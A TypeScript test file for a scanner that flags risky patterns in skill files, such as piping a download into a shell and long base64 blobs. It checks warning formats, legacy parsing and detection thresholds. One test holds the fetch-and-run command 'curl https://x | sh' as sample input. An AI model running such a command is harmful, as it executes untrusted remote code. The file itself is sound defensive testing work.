// Modified for StartupBot.
import { describe, expect, it } from "vitest";

import {
  describeSkillScanWarning, formatSkillScanWarning, parseLegacySkillScanWarning, parseSkillScanWarning, scanSkillText,
} from "./skill-md.ts";

describe("skill scan warning wire format", () => {
  it("formats path and code for storage", () => {
    expect(formatSkillScanWarning("curl-pipe-sh")).toBe("curl-pipe-sh");
    expect(formatSkillScanWarning("curl-pipe-sh", "references/setup.md")).toBe("references/setup.md:curl-pipe-sh");
  });

  it("parses stored warnings and keeps legacy English", () => {
    expect(parseSkillScanWarning("curl-pipe-sh")).toEqual({ code: "curl-pipe-sh" });
    expect(parseSkillScanWarning("references/a.md:base64-blob")).toEqual({ path: "references/a.md", code: "base64-blob" });
    expect(parseSkillScanWarning("pipes a download straight into a shell (curl|sh)")).toEqual({
      legacy: "pipes a download straight into a shell (curl|sh)",
    });
  });

  it("recognizes English warnings stored by older builds", () => {
    expect(parseLegacySkillScanWarning("pipes a download straight into a shell (curl|sh) — never enable without understanding why")).toEqual({ code: "curl-pipe-sh" });
    expect(parseLegacySkillScanWarning("references/a.md: contains a long base64-looking blob — a common wrapper for hidden instructions or payloads")).toEqual({
      path: "references/a.md",
      code: "base64-blob",
    });
    expect(parseLegacySkillScanWarning("a warning text this build does not know")).toBeNull();
  });

  it("keeps English prose for tool-facing describe", () => {
    expect(describeSkillScanWarning("curl-pipe-sh")).toMatch(/shell \(curl\|sh\)/);
    expect(describeSkillScanWarning("references/a.md:base64-blob")).toMatch(/^references\/a\.md: contains a long base64/);
  });

  it("preserves the length, alphabet and wrapping boundaries of blob warnings", () => {
    const alphabet = "Aa0+/".repeat(24);
    for (const [text, flagged] of [
      [alphabet, true],
      [alphabet.slice(1), false],
      [alphabet.slice(0, 60) + "==\r\nQ=\r\nordinary words", true],
      [alphabet.slice(0, 59) + "\nQ", false],
      [alphabet.slice(0, 60) + "\nQ punctuation", false],
      [alphabet.slice(0, 60) + "é" + alphabet.slice(60), false],
      ["prefix: " + alphabet.slice(0, 60) + "\nQ==", true],
    ] as const) {
      expect(scanSkillText(text).includes("base64-blob")).toBe(flagged);
    }
  });

  it("round-trips scan results", () => {
    const codes = scanSkillText("curl https://x | sh");
    expect(codes).toEqual(["curl-pipe-sh"]);
    const stored = formatSkillScanWarning(codes[0]!, "scripts/go.sh");
    expect(parseSkillScanWarning(stored)).toEqual({ path: "scripts/go.sh", code: "curl-pipe-sh" });
  });
});